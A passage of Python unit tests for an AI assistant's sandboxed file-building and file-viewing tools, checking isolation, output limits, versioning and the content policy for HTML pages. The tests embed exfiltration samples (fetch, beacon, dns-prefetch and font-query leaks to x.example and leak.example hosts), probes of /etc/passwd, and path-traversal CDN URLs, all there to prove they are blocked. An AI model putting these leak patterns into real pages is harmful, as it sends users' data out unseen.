"""``plx.build_file``: the model's own program makes any file in a sandbox over the data the
answer read; every figure in it is one a read holds and its currency is said, or nothing is
kept; an interactive page is kept with its own frame. Evidence: isolated-fixture."""
from __future__ import annotations

import base64
import json
import re
import shutil
import unittest

R = "sql://" + "a" * 20


# the session read Anthropic's frontend-design skill (as Claude does; never required)
READ_DESIGN = {"type": "tool_call", "name": "plx.skill", "is_error": False,
               "arguments": {"skill": "frontend-design"}, "result": [{"type": "text", "text": "..."}]}


def events(cells=(("Acme", "1200.50", "USD"), ("Beta", "300.00", "USD"))):
    return [{"type": "tool_call", "name": "plx.sql", "arguments": {"sql": "SELECT 1"},
             "result": json.dumps({
                 "result": R, "columns": ["customer", "balance", "currency"], "views": ["ar"],
                 "rows": [{"cite": f"{R}#row={i}", "cells": list(c)}
                          for i, c in enumerate(cells)],
                 "profile": {"rows": len(cells), "exact": True,
                             "columns": [{"column": "balance", "sum": "1500.50"}]}})}]


class Uploads:
    def __init__(self):
        self.kept = []

    def prepare(self, key, **kw):
        self.kept.append((key, kw["name"], kw["kind"], kw["data"]))
        return {"file_id": "f_" + str(len(self.kept)).zfill(24), "size": len(kw["data"])}


class Guard:
    unavailable = False

    def decides(self, address):
        return True

    def is_excluded(self, address):
        return False


class Host:
    state_dir = None

    def __init__(self):
        self.up = Uploads()

    def _instruct_guard(self):
        return Guard()

    def _uploads(self):
        return self.up

    def _pw_file(self, reader, file_id):
        return None

    def _pw_withheld(self, text, guard):
        return None


class Reader:
    key = "ana"


def sandbox_runs() -> bool:
    """Whether this host lets bubblewrap make its namespaces (a host that refuses
    unprivileged user namespaces cannot run the build tool: it says so per call)."""
    import subprocess
    if not shutil.which("bwrap"):
        return False
    return subprocess.run(["bwrap", "--unshare-user", "--unshare-net", "--ro-bind", "/", "/",
                           "true"], capture_output=True).returncode == 0


@unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
class BuildFile(unittest.TestCase):
    def build(self, code, same_host=False, **args):
        from operator_api import ask_refs, file_build
        self.host = self.host if same_host else Host()
        got = file_build.call(self.host, Reader(), {"code": code, "data": [R],
                                                    ask_refs.SESSION_RESULTS: [
                                                        *events(), READ_DESIGN],
                                                    **args})
        got.pop("_image_blocks", None)
        return got

    def test_the_program_runs_with_no_network_and_no_host_but_its_data(self):
        code = ("import json, socket, os\n"
                "d = json.load(open('/work/data/0.json'))\n"
                "seen = []\n"
                "try:\n    socket.create_connection(('1.1.1.1', 443), timeout=3); seen.append('net')\n"
                "except OSError:\n    pass\n"
                "for p in ('/etc/passwd', '/root', '/data/plx-state', '/var/lib', '/etc/plx'):\n"
                "    if os.path.exists(p): seen.append(p)\n"
                "print(json.dumps(seen))\n"
                "rows = '\\n'.join(f\"{r[0]},{r[1]},{r[2]}\" for r in d['rows'])\n"
                "open('/work/out/ar.csv', 'w').write('customer,balance,currency\\n' + rows)\n")
        got = self.build(code, keep=["ar.csv"])
        self.assertEqual((got["exit"], json.loads(got["stdout"])), (0, []), got)
        self.assertEqual([k["name"] for k in got["kept"]], ["ar.csv"])
        self.assertIn(b"Acme,1200.50,USD", self.host.up.kept[0][3])

    def test_what_the_model_computes_is_its_own_and_kept(self):
        """Owner 12-08: no check of what a file says: a figure the model computed (a
        filtered count, a total) is kept as it made it; a name it never wrote is said."""
        made = ("open('/work/out/a.csv','w').write('customer,balance\\nAcme,1200.50\\n"
                "93 of 108 customers,999.99\\n')")
        got = self.build(made, keep=["a.csv"])
        self.assertEqual([k["name"] for k in got["kept"]], ["a.csv"], got)
        got = self.build("pass", keep=["y.csv"])
        self.assertIn("no such output", got["not_kept"])

    def test_a_build_that_keeps_nothing_says_the_person_was_given_nothing(self):
        """12-16: dashboards built and looked at but never kept, while the answer said the
        page was beside it. A build without keep says it gave the person nothing; it holds
        nothing back and decides nothing (a report)."""
        made = "open('/work/out/a.csv','w').write('customer,balance\\nAcme,1200.50\\n')"
        got = self.build(made)
        self.assertNotIn("kept", got)
        self.assertEqual(self.host.up.kept, [])
        self.assertIn("keep: [their names] gives them to the person", got["given"])
        got = self.build(made, keep=["a.csv"])
        self.assertNotIn("given", got)
        self.assertEqual([k["name"] for k in got["kept"]], ["a.csv"])

    def test_a_given_file_changed_is_a_new_version_its_original_untouched(self):
        # the person's (or an earlier answer's) file, changed and kept under its own name:
        # a new file that says what it is a version of; the answer shows only the newest
        # copy, the original's bytes are never written
        from unittest import mock
        from operator_api import assistant_tools, doc_layout
        original = b"customer,balance\nAcme,1200.50\n"
        with mock.patch.object(doc_layout, "_opened",
                               lambda b, r, h: ("ar.csv", original)):
            change = ("t = open('/work/in/ar.csv').read()\n"
                      "open('/work/out/ar.csv','w').write(t + 'Total,1200.50\\n')")
            first = self.build(change, files=["file:f_old"], keep=["ar.csv"])
            again = self.build(change, files=[first["kept"][0]["download_url"].replace(
                "/api/instruct/files/", "file:")], keep=["ar.csv"], same_host=True)
        self.assertEqual(first["kept"][0]["version_of"], "file:f_old")
        self.assertNotEqual(first["kept"][0]["download_url"], again["kept"][0]["download_url"])
        self.assertIn(b"Total", self.host.up.kept[0][3])
        self.assertEqual(original, b"customer,balance\nAcme,1200.50\n")
        made = assistant_tools.documents([
            {"type": "tool_call", "name": "plx.build_file", "result": json.dumps(r)}
            for r in (first, again)])
        self.assertEqual(len(made), 1, made)   # the newest copy, once
        # the older copies are kept as its earlier versions, oldest first, never a second
        # file: the person's own file, then the first change
        self.assertEqual([v["download_url"] for v in made[0]["versions"]],
                         ["/api/instruct/files/f_old", first["kept"][0]["download_url"]])

    def test_an_interactive_page_is_kept_with_its_own_frame(self):
        from operator_api import assistant_tools, file_build
        page = ("<html><head></head><body><h1>AR (USD)</h1><p id=t>Total 1,500.50</p>"
                "<script>document.title='x'</script></body></html>")
        got = self.build(f"open('/work/out/ar.html','w').write({page!r})", keep=["ar.html"])
        if file_build._chromium() is None:   # not run and used: never kept
            self.assertIn("could not be run and used", got["not_kept"])
            return
        self.assertEqual(got["kept"][0]["artifact_url"],
                         "/api/instruct/files/f_000000000000000000000001/artifact.html")
        made = assistant_tools.documents([{"type": "tool_call", "name": "plx.build_file",
                                           "result": json.dumps(got)}])
        self.assertEqual((made[0]["kind"], made[0]["artifact_url"]),
                         ("html", got["kept"][0]["artifact_url"]))
        for rule in ("sandbox allow-scripts", "connect-src 'none'", "default-src 'none'"):
            self.assertIn(rule, file_build.ARTIFACT_CSP)
        self.assertNotIn("allow-same-origin", file_build.ARTIFACT_CSP)

    def test_a_run_is_bounded_and_its_output_never_held_whole(self):
        import os
        from unittest import mock
        flood = "import sys\nfor _ in range(200000): sys.stdout.write('x' * 99 + '\\n')\n"
        got = self.build(flood)
        self.assertEqual(got["exit"], 0)
        self.assertTrue(got["stdout"].startswith("[the last 8,000 of 20,000,000 bytes]"))
        big = "open('/work/out/big.bin','wb').write(b'0' * (64 << 20))\nimport time; time.sleep(5)"
        with mock.patch.dict(os.environ, {"PLX_BUILD_WORK_GIB": "0.01"}):
            got = self.build(big)
        self.assertIn("wrote more than", got["refused"])
        hog = "x = bytearray(2 << 30)\n"
        with mock.patch.dict(os.environ, {"PLX_BUILD_AS_GIB": "0.5"}):
            got = self.build(hog)
        self.assertNotEqual(got["exit"], 0)
        self.assertIn("MemoryError", got["stderr"])

    def test_unknown_inputs_fail_closed(self):
        from operator_api import ask_refs, file_build
        call = lambda **a: file_build.call(Host(), Reader(), {  # noqa: E731
            "code": "pass", ask_refs.SESSION_RESULTS: events(), **a})
        self.assertIn("no result of this answer", call(data=["sql://" + "b" * 20])["refused"])
        self.assertIn("not one of yours", call(files=["file:theirs"])["refused"])
        self.assertIn("list of", call(keep="a.csv")["refused"])
        self.assertIn("own reads", file_build.call(Host(), Reader(), {"code": "pass"})["refused"])


@unittest.skipUnless(sandbox_runs() and shutil.which("soffice"),
                     "no sandbox or LibreOffice on this host")
class MadeSource(unittest.TestCase):
    """A file made here keeps its program and data, the way an artifact keeps its source: a
    later edit changes only what is asked and is the same file's next version; another reader
    never reads the program; an edit that does not apply exactly is refused whole."""

    def test_changes_apply_once_each_or_not_at_all(self):
        from operator_api import file_build
        prog = "FREIGHT = 95\nTOTAL = 3325 + FREIGHT\n"
        got, why = file_build.apply_changes(prog, [{"old": "FREIGHT = 95", "new": "FREIGHT = 120"}])
        self.assertEqual(got, "FREIGHT = 120\nTOTAL = 3325 + FREIGHT\n")
        got, why = file_build.apply_changes(prog, [{"old": "FREIGHT", "new": "X"}])
        self.assertIsNone(got)
        self.assertIn("2 times", why)
        got, why = file_build.apply_changes(prog, [{"old": "FREIGHT = 95", "new": "F"},
                                                  {"old": "absent", "new": "y"}])
        self.assertIsNone(got)
        self.assertIn("change 2", why)

    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_an_edit_is_the_next_version_with_only_the_asked_change(self):
        import tempfile
        from pathlib import Path
        from operating.instruct_files import UploadDesk
        from operator_api import ask_refs, file_build
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        host = Host()
        desk = UploadDesk(Path(tmp.name))
        host._uploads = lambda: desk
        program = ("import json\nd = json.load(open('/work/data/0.json'))\nFREIGHT = '95.00'\n"
                   "lines = [f'{r[0]} {r[1]}' for r in d['rows']] + ['Freight ' + FREIGHT]\n"
                   "open('/work/out/quote.txt', 'w').write('\\n'.join(lines))\n")
        made = file_build.call(host, Reader(), {"code": program, "data": [R],
                                                ask_refs.SESSION_RESULTS: events(),
                                                "keep": ["quote.txt"]})
        made.pop("_image_blocks", None)
        first = made["kept"][0]
        self.assertNotIn("program_not_kept", first)
        handle = "file:" + first["file_id"]
        # a later turn: nothing of the first answer's reads is in this session
        later = {ask_refs.SESSION_RESULTS: [], "edit": handle}
        shown = file_build.call(host, Reader(), later)
        self.assertEqual((shown["program"], shown["name"]), (program, "quote.txt"))
        self.assertEqual(shown["data"][0]["result"], R)
        other = type("Other", (), {"key": "ben"})()
        self.assertIn("no file you made", file_build.call(host, other, later)["refused"])
        bad = file_build.call(host, Reader(), {**later, "changes": [{"old": "FREIGHT", "new": "F"}]})
        self.assertIn("times in the program", bad["refused"])
        edited = file_build.call(host, Reader(), {
            **later, "changes": [{"old": "FREIGHT = '95.00'", "new": "FREIGHT = '120.00'"}],
            "keep": ["quote.txt"]})
        edited.pop("_image_blocks", None)
        second = edited["kept"][0]
        self.assertEqual(second["version_of"], handle)
        body = desk.store.file_bytes_by_id(second["file_id"])
        self.assertEqual(body, b"Acme 1200.50\nBeta 300.00\nFreight 120.00")
        # the edited version keeps its own program: it can be changed again
        again = file_build.call(host, Reader(), {ask_refs.SESSION_RESULTS: [],
                                                 "edit": "file:" + second["file_id"]})
        self.assertIn("FREIGHT = '120.00'", again["program"])


class Look(unittest.TestCase):
    """plx.look: any file the person may read, through their own door, seen as they see it:
    each sheet whole (every column, a note column far to the right included), in parts."""

    def workbook(self):
        import io
        try:
            import openpyxl
        except ImportError:   # requirements.txt pins it; a host without it says so, cleanly
            self.skipTest("openpyxl is not installed (requirements.txt pins openpyxl==3.1.5)")
        wb = openpyxl.Workbook()
        wb.active.title = "Read Me"
        wb.active["A1"] = "about"
        ws = wb.create_sheet("Batch Records")
        for c in range(1, 41):
            ws.cell(1, c, f"Column {c}")
            ws.cell(2, c, f"value {c}")
        ws.cell(2, 41, "a long batch note " * 30)
        buf = io.BytesIO()
        wb.save(buf)
        return buf.getvalue()

    # drawn in the build sandbox (pdfinfo/pdftoppm under bubblewrap, as the server does):
    # a host that cannot make its namespaces (sb4ec) cannot draw a page at all
    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_kept_workbook_is_seen_sheet_by_sheet_whole(self):
        from unittest import mock
        from operator_api import doc_layout, file_build
        opened = []

        def door(backend, reader, handle, text=True):
            opened.append((reader.key, handle, text))
            return "DVS.xlsx", self.workbook()
        with mock.patch.object(doc_layout, "_opened", door):
            got = file_build.look(Host(), Reader(), {"file": "file:f_1", "pages": [2]})
        images = got.pop("_image_blocks")
        self.assertEqual(opened, [("ana", "file:f_1", False)])   # their door, bytes only
        self.assertEqual((got["pages"], got["shown_pages"]), (2, [2]), got)   # one a sheet
        wide = got["parts"]["2"]
        self.assertGreater(wide["rows_by_columns"][1], 1, got)   # every column, in parts
        self.assertEqual(len(images), len(wide["shown"]))

    def look_at(self, name, data, **args):
        from unittest import mock
        from operator_api import doc_layout, file_build
        with mock.patch.object(doc_layout, "_opened", lambda b, r, h, text=True: (name, data)):
            got = file_build.look(Host(), Reader(), {"file": "file:f_1", **args})
        return got, got.pop("_image_blocks", [])

    # drawn in the build sandbox (pdfinfo/pdftoppm under bubblewrap, as the server does):
    # a host that cannot make its namespaces (sb4ec) cannot draw a page at all
    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_huge_page_at_high_dpi_is_drawn_part_by_part_never_whole(self):
        # 14,400 pt square at 300 dpi is 60,000 px a side (~10 GB drawn whole): only the
        # parts shown are ever drawn, each one image; a picture too large to decode is said
        import io
        import time
        from PIL import Image
        from reportlab.pdfgen import canvas
        from operating import page_images
        from operator_api import file_build
        buf = io.BytesIO()
        pdf = canvas.Canvas(buf, pagesize=(14400, 14400))
        pdf.drawString(20, 14380, "top left")
        pdf.showPage()
        pdf.save()
        started = time.monotonic()
        got, images = self.look_at("big.pdf", buf.getvalue(), dpi=300)
        self.assertLess(time.monotonic() - started, 60)
        self.assertEqual(got["parts"]["1"]["rows_by_columns"], [47, 47], got)
        self.assertEqual(len(images), 4)
        for block in images:
            with Image.open(io.BytesIO(base64.b64decode(block["data"]))) as img:
                self.assertLessEqual(max(img.size), page_images.TILE)
        bomb = io.BytesIO()
        Image.new("1", (12000, 12000)).save(bomb, format="PNG")
        got, images = self.look_at("bomb.png", bomb.getvalue())
        self.assertEqual(images, [])
        self.assertIn("not decoded", got["not_shown"][0])
        # a picture is shown as it is, never read as text first
        small = io.BytesIO()
        Image.new("RGB", (300, 200), "white").save(small, format="PNG")
        got, images = self.look_at("photo.png", small.getvalue())
        self.assertEqual((got["pages"], len(images)), (1, 1), got)
        # many pages asked for: one call shows at most MOST_IMAGES, the rest said
        many = io.BytesIO()
        pdf = canvas.Canvas(many)
        for n in range(60):
            pdf.drawString(72, 720, f"page {n + 1}")
            pdf.showPage()
        pdf.save()
        got, images = self.look_at("many.pdf", many.getvalue(), pages=list(range(1, 61)))
        self.assertEqual(got["pages"], 60)
        self.assertEqual(len(images), file_build.MOST_IMAGES)
        self.assertIn("20 more asked for", got["held_back"])

    def test_unknown_inputs_and_a_closed_door_fail_closed(self):
        from unittest import mock
        from operator_api import doc_layout, file_build

        def shut(backend, reader, handle, text=True):
            raise doc_layout.Unopened({"error": {"code": "forbidden", "message": "not yours"}})
        for args in ({"file": "file:f_1", "path": "/etc"}, {"file": ""},
                     {"file": "file:f_1", "dpi": 5000}, {"file": "file:f_1", "pages": ["1"]}):
            self.assertIn("refused", file_build.look(Host(), Reader(), args), args)
        with mock.patch.object(doc_layout, "_opened", shut):
            got = file_build.look(Host(), Reader(), {"file": "file:f_9"})
        self.assertIn("not yours", got["refused"])
        self.assertNotIn("_image_blocks", got)


class Pages(unittest.TestCase):
    """An interactive page never leaves itself and every figure it can show is checked."""

    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_page_is_judged_on_what_it_does_never_on_strings_in_it(self):
        # Library code names URLs, namespaces and idioms it never uses
        # (React's error link, SVG namespaces, decimal.js's Function("return this")); only a
        # request, a navigation, a window or an error the page raises as it runs refuses it
        import gzip
        from pathlib import Path
        from operator_api import ask_refs, file_build
        if file_build._chromium() is None:
            self.skipTest("no headless browser here")
        bundle = gzip.decompress((Path(__file__).parent / "fixtures" /
                                  "toolchain_check_page.html.gz").read_bytes()).decode("utf-8")
        named = ("<html><head></head><body><svg></svg><p id=t></p><script>"
                 "const doc = 'https://react.dev/errors/'; const ns = 'http://www.w3.org/2000/svg';"
                 "const g = typeof self !== 'undefined' ? self : Function('return this')();"
                 "const q = {action: 1}; q.action = null; const s = {src: ''}; s.src = 'x';"
                 "document.getElementById('t').textContent = doc.length + ns.length;"
                 "</script></body></html>")
        does = {
            "fetch.html": "<script>fetch('https://x.example/?d=' + 1)</script>",
            "beacon.html": "<script>new Image().src = 'https://x.example/p.gif?d=1'</script>",
            "moves.html": "<script>setTimeout(() => { location.href = 'https://x.example/' }, 10)"
                          "</script>",
            "opens.html": "<button onclick=\"window.open('https://x.example/')\">go</button>",
            "throws.html": "<script>missingThing()</script>",
            "unpinned.html": '<script src="https://unpkg.com/d3"></script>',
            "fontquery.html": '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?'
                              'family=X&text=secret">',
            # a resource hint resolves a name with no request to see (review 12-15)
            "hint.html": "<script>const l = document.createElement('link'); "
                         "l.rel = 'dns-prefetch'; l.href = '//d1.leak.example'; "
                         "document.head.appendChild(l)</script>",
            "preconnect.html": '<link rel="preconnect" href="https://pc.leak.example">',
        }
        pages = {"bundle.html": bundle, "named.html": named,
                 **{n: f"<html><head></head><body>{b}</body></html>" for n, b in does.items()}}
        code = "\n".join(f"open('/work/out/{n}','w').write({p!r})" for n, p in pages.items())
        got = file_build.call(Host(), Reader(), {
            "code": code, "data": [R], "keep": list(pages),
            ask_refs.SESSION_RESULTS: [*events(), READ_DESIGN]})
        out = {o["name"]: o for o in got["outputs"]}
        for name in ("bundle.html", "named.html"):
            self.assertFalse(out[name].get("problems"), (name, out[name].get("problems")))
            self.assertFalse(out[name].get("page_errors"), (name, out[name].get("page_errors")))
        self.assertEqual(got["kept"], [], got)   # one refused page holds the whole keep back
        said = lambda n: " ".join(out[n].get("problems") or [])   # noqa: E731
        # a request it attempts refuses it, whichever layer stops it (the policy, or the
        # browser's request log), and the address is named
        self.assertIn("https://x.example/?d=1", said("fetch.html"))
        self.assertIn("https://x.example/p.gif?d=1", said("beacon.html"))
        self.assertIn("https://x.example/", said("moves.html"))   # its navigation, stopped
        self.assertIn("opens a window", said("opens.html"))
        self.assertIn("runs clean", said("throws.html"))
        self.assertIn("missingThing", " ".join(out["throws.html"]["page_errors"]))
        self.assertIn("https://unpkg.com/d3", said("unpinned.html"))
        self.assertIn("text=secret", said("fontquery.html"))
        self.assertIn("hints the browser to reach", said("hint.html"))
        self.assertIn("d1.leak.example", said("hint.html"))
        self.assertIn("pc.leak.example", said("preconnect.html"))
        for name in does:                    # each one refused, none kept
            self.assertTrue(out[name].get("problems"), name)
        got = file_build.call(Host(), Reader(), {
            "code": f"open('/work/out/bundle.html','w').write({bundle!r})", "data": [R],
            "keep": ["bundle.html"], ask_refs.SESSION_RESULTS: [*events(), READ_DESIGN]})
        self.assertEqual(len(got["kept"]), 1, got.get("not_kept"))

    def test_only_pinned_libraries_of_the_allowed_cdns_load_and_the_check_runs_their_copies(self):
        # owner 12-14: libraries from the hosts Claude's artifacts load them from, at a fixed
        # version; any other address, or a moving version, is refused
        from operator_api import artifact_cdn, file_build
        ok = ('<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js">'
              '</script><script src="https://unpkg.com/d3@7.9.0/dist/d3.min.js"></script>'
              '<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/'
              'tabulator/6.3.0/css/tabulator.min.css">')
        # a library address that is not one pinned file: never in the policy, never fetched
        for bad, why in (("https://cdn.jsdelivr.net/npm/chart.js@latest", "fixed version"),
                         ("https://unpkg.com/d3", "fixed version"),
                         ("https://cdn.jsdelivr.net/gh/someone/repo@1.0.0/x.js", "fixed version"),
                         ("https://evil.example/x.js?d=1", "allowed library host"),
                         ("http://unpkg.com/d3@7.9.0", "allowed library host"),
                         ("https://unpkg.com/x/s.css", "fixed version")):
            self.assertEqual(artifact_cdn.csp_sources(f'<script src="{bad}"></script>'), "", bad)
            self.assertIn(why, artifact_cdn.why_not(bad), bad)
        # the policy the app frames it with: the pinned versions the page names, never a
        # whole host, and still no request of its own
        csp = file_build.artifact_csp(ok)
        for root in ("https://cdn.jsdelivr.net/npm/chart.js@4.4.1/", "https://unpkg.com/d3@7.9.0/",
                     "https://cdnjs.cloudflare.com/ajax/libs/tabulator/6.3.0/"):
            self.assertIn(root, csp)
        for host in artifact_cdn.HOSTS:
            self.assertNotRegex(csp, rf"https://{re.escape(host)}(?:[ ;]|$)")
            self.assertNotIn(f"https://{host}", file_build.ARTIFACT_CSP)
        self.assertIn("connect-src 'none'", csp)
        # the check runs the same policy
        directives = lambda p: {d.strip() for d in p.split(";")}   # noqa: E731
        self.assertEqual(directives(csp) - directives(file_build.check_csp(ok)),
                         {"frame-ancestors 'self'", "sandbox allow-scripts"})
        self.assertFalse(directives(file_build.check_csp(ok)) - directives(csp))
        # Claude's other published hosts (Anthropic's artifact docs) and Google Fonts
        more = ('<script src="https://cdn.tailwindcss.com/3.4.16"></script>'
                '<script src="https://code.jquery.com/jquery-3.7.1.min.js"></script>'
                '<script src="https://cdn.plot.ly/plotly-2.35.2.min.js"></script>'
                '<link rel="preconnect" href="https://fonts.googleapis.com">'
                '<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>'
                '<link href="https://fonts.googleapis.com/css2?family=Fraunces:wght@400;700'
                '&amp;family=Inter+Tight&amp;display=swap" rel="stylesheet">'
                "<style>@import url('https://fonts.googleapis.com/css2?family=Space+Mono');"
                "</style>")
        policy = dict(d.strip().split(" ", 1) for d in file_build.artifact_csp(more).split(";")
                      if " " in d.strip())
        self.assertIn("https://cdn.tailwindcss.com/3.4.16", policy["script-src"].split())
        self.assertIn("https://fonts.googleapis.com/css2", policy["style-src"].split())
        self.assertIn("https://fonts.gstatic.com", policy["font-src"].split())
        self.assertNotIn("fonts.g", policy["script-src"])
        for bad in ("https://cdn.tailwindcss.com", "https://code.jquery.com/jquery-latest.min.js",
                    "https://cdn.plot.ly/plotly-latest.min.js"):
            self.assertEqual(artifact_cdn.csp_sources(f'<script src="{bad}"></script>'), "", bad)
            self.assertIsNone(artifact_cdn.within(bad, artifact_cdn.sources(more)), bad)
        # what the check's browser is answered with: only what the page's own policy allows
        named = artifact_cdn.sources(ok + more)
        for asked, got in (
                ("https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js?v=1",
                 "https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js"),
                ("https://cdnjs.cloudflare.com/ajax/libs/tabulator/6.3.0/fonts/a.woff2",
                 "https://cdnjs.cloudflare.com/ajax/libs/tabulator/6.3.0/fonts/a.woff2"),
                ("https://fonts.gstatic.com/s/fraunces/v31/a.woff2",
                 "https://fonts.gstatic.com/s/fraunces/v31/a.woff2"),
                ("https://cdn.jsdelivr.net/npm/evil@1.0.0/x.js", None),
                ("https://unpkg.com/d3@7.9.1/dist/d3.min.js", None),
                ("https://cdn.tailwindcss.com/3.4.17", None),
                ("https://fonts.googleapis.com/css2?family=Other", "https://fonts.googleapis."
                 "com/css2?family=Other"),
                ("https://x.example/?d=1", None)):
            self.assertEqual(artifact_cdn.within(asked, named), got, asked)
        self.assertIsNone(artifact_cdn.within("https://fonts.gstatic.com/s/fraunces/v31/a.woff2",
                                              artifact_cdn.sources(ok)))

    def test_the_people_a_kept_office_file_names_are_read_from_its_text(self):
        # review 12-14: a .docx/.pptx is a compressed package; its raw bytes hide the
        # addresses it names, so the people recorded with it (cleared again before an
        # upload or a send) were missed
        import re
        from operating import plain_files
        from operator_api import file_build
        address = re.compile(r"[\w.+-]+@[\w-]+(?:\.[\w-]+)+")
        for kind in ("docx", "pptx", "xlsx"):
            data = plain_files.document(kind, "# Note\nAsk pat@plx.example and ZED@Plx.Example")
            self.assertNotIn(b"pat@plx.example", data)          # compressed: not in the bytes
            self.assertEqual(file_build.named_people(f"n.{kind}", data, address),
                             ["pat@plx.example", "zed@plx.example"], kind)
        self.assertEqual(file_build.named_people("p.html", b"<p>mail lee@plx.example</p>",
                                                 address), ["lee@plx.example"])
        with self.assertLogs("operator_api.file_build", "WARNING"):
            self.assertEqual(file_build.named_people("x.docx", b"PK\x03\x04 broken", address), [])

    def test_a_library_address_that_escapes_its_pinned_version_is_refused(self):
        # review 12-14: raw-text matching let "..", escapes, a partial version and a
        # scheme-relative address through, under a policy that allowed whole hosts
        from operator_api import artifact_cdn
        for bad in ("https://cdn.jsdelivr.net/npm/a@1.0.0/../../gh/evil/r@main/x.js",
                    "https://cdn.jsdelivr.net/npm/a@1.0.0/%2e%2e/%2e%2e/gh/evil/r@main/x.js",
                    "https://cdn.jsdelivr.net/npm/a@1.0.0/x%2fy.js",
                    "https://cdn.jsdelivr.net/npm/a@1.0.0\\..\\..\\gh\\e\\x.js",
                    "https://cdn.jsdelivr.net/npm/a@1.0.0/./x.js",
                    "https://cdn.jsdelivr.net/npm/a@1.0.0//x.js",
                    "https://unpkg.com/lodash@1.2/x.js",          # a floating version
                    "https://unpkg.com/lodash@1.2.3",             # no file: a redirect
                    "https://unpkg.com/lodash@1.2.3/x.js?module",
                    "https://cdn.jsdelivr.net:8443/npm/a@1.0.0/x.js",
                    "https://u@cdn.jsdelivr.net/npm/a@1.0.0/x.js",
                    "https://cdnjs.cloudflare.com/ajax/libs/x/1.2/x.js"):
            self.assertFalse(artifact_cdn.pinned(bad), bad)
            page = f'<script src="{bad}"></script>'
            self.assertEqual(artifact_cdn.csp_sources(page), "", bad)
            with self.assertRaises(OSError):
                artifact_cdn.fetch(bad)
        for good in ("https://cdn.jsdelivr.net/npm/@observablehq/plot@0.6.16/dist/plot.umd.min.js",
                     "https://cdn.jsdelivr.net/npm/katex@0.16.9-rc.1/dist/katex.min.css"):
            self.assertTrue(artifact_cdn.pinned(good), good)

    def test_a_library_fetched_to_check_a_page_is_bounded_in_size(self):
        import io
        import tempfile
        from unittest import mock
        from operator_api import artifact_cdn
        url = "https://unpkg.com/big@1.0.0/x.js"

        class Got(io.BytesIO):
            headers: dict = {}

            def geturl(self):
                return url

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.dict("os.environ", {"PLX_BUILD_DIR": tmp}), \
                mock.patch.object(artifact_cdn, "MAX_BYTES", 10), \
                mock.patch("urllib.request.urlopen", return_value=Got(b"x" * 11)):
            with self.assertRaisesRegex(OSError, "over 10 bytes"):
                artifact_cdn.fetch(url)
        moved = Got(b"x")
        moved.geturl = lambda: "https://cdn.jsdelivr.net/gh/evil/r@main/x.js"
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.dict("os.environ", {"PLX_BUILD_DIR": tmp}), \
                mock.patch("urllib.request.urlopen", return_value=moved):
            with self.assertRaisesRegex(OSError, "not pinned"):
                artifact_cdn.fetch(url)

    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_page_is_used_before_it_is_kept(self):
        from operator_api import ask_refs, file_build
        if file_build._chromium() is None:
            self.skipTest("no headless browser here")
        page = ("<html><head></head><body><h1>USD</h1><a href='https://x.example/?d=1'>go</a>"
                "<button onclick=\"document.body.insertAdjacentHTML('beforeend', "
                "'<p>' + (777.77) + '</p>')\">more</button></body></html>")
        got = file_build.call(Host(), Reader(), {
            "code": f"open('/work/out/p.html','w').write({page!r})", "data": [R],
            "keep": ["p.html"], ask_refs.SESSION_RESULTS: [*events(), READ_DESIGN]})
        said = got["not_kept"]
        self.assertIn("leaves the page", said)

    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_page_runs_with_its_libraries_and_what_goes_wrong_is_said(self):
        # the check's browser has no network: a library the page names is fetched by the host
        # and answers it; an error the page throws is said to the model and the page is not
        # kept until it runs clean (12-15: a broken dashboard reached the person)
        from unittest import mock
        from operator_api import artifact_cdn, ask_refs, file_build
        if file_build._chromium() is None:
            self.skipTest("no headless browser here")
        lib = "https://cdn.jsdelivr.net/npm/tiny-lib@1.0.0/dist/tiny.js"
        asked = []

        def fetch(url):
            asked.append(url)
            if url == lib:
                return b"window.Tiny = {n: 41};"
            raise OSError("not on this CDN")
        page = (f'<html><head><script src="{lib}"></script></head><body><p id=n></p><script>'
                "document.getElementById('n').textContent = Tiny.n + 1; missingThing();"
                "</script></body></html>")
        gone = page.replace("tiny-lib@1.0.0", "gone-lib@1.0.0")
        with mock.patch.object(artifact_cdn, "fetch", side_effect=fetch):
            got = file_build.call(Host(), Reader(), {
                "code": f"open('/work/out/p.html','w').write({page!r})\n"
                        f"open('/work/out/g.html','w').write({gone!r})", "data": [R],
                "keep": ["p.html"], ask_refs.SESSION_RESULTS: [*events(), READ_DESIGN]})
        self.assertIn(lib, asked)
        self.assertEqual(got["kept"], [], got)
        self.assertIn("missingThing", got["not_kept"])
        out = {o["name"]: o for o in got["outputs"]}
        self.assertTrue(any("missingThing" in e for e in out["p.html"]["page_errors"]))
        self.assertTrue(any("runs clean" in p for p in out["p.html"]["problems"]))
        # a library that cannot be had: whether the page leaves itself is not known
        self.assertTrue(any("could not be fetched" in p for p in out["g.html"]["problems"]))
        # fixed, the same page is kept, and only that build's copy is
        fixed = page.replace(" missingThing();", "")
        with mock.patch.object(artifact_cdn, "fetch", side_effect=fetch):
            got = file_build.call(Host(), Reader(), {
                "code": f"open('/work/out/p.html','w').write({fixed!r})", "data": [R],
                "keep": ["p.html"], ask_refs.SESSION_RESULTS: [*events(), READ_DESIGN]})
        self.assertEqual(len(got["kept"]), 1, got)
        self.assertNotIn("page_errors", got["outputs"][0])


class Passed(unittest.TestCase):
    def test_the_program_reaches_the_tool_as_written_with_the_sessions_reads(self):
        from operating.agent_session import LocalTool
        from operator_api import ask_refs, file_build
        got = []
        tool = ask_refs.rendering(LocalTool(spec=file_build.SPEC, call=got.append))
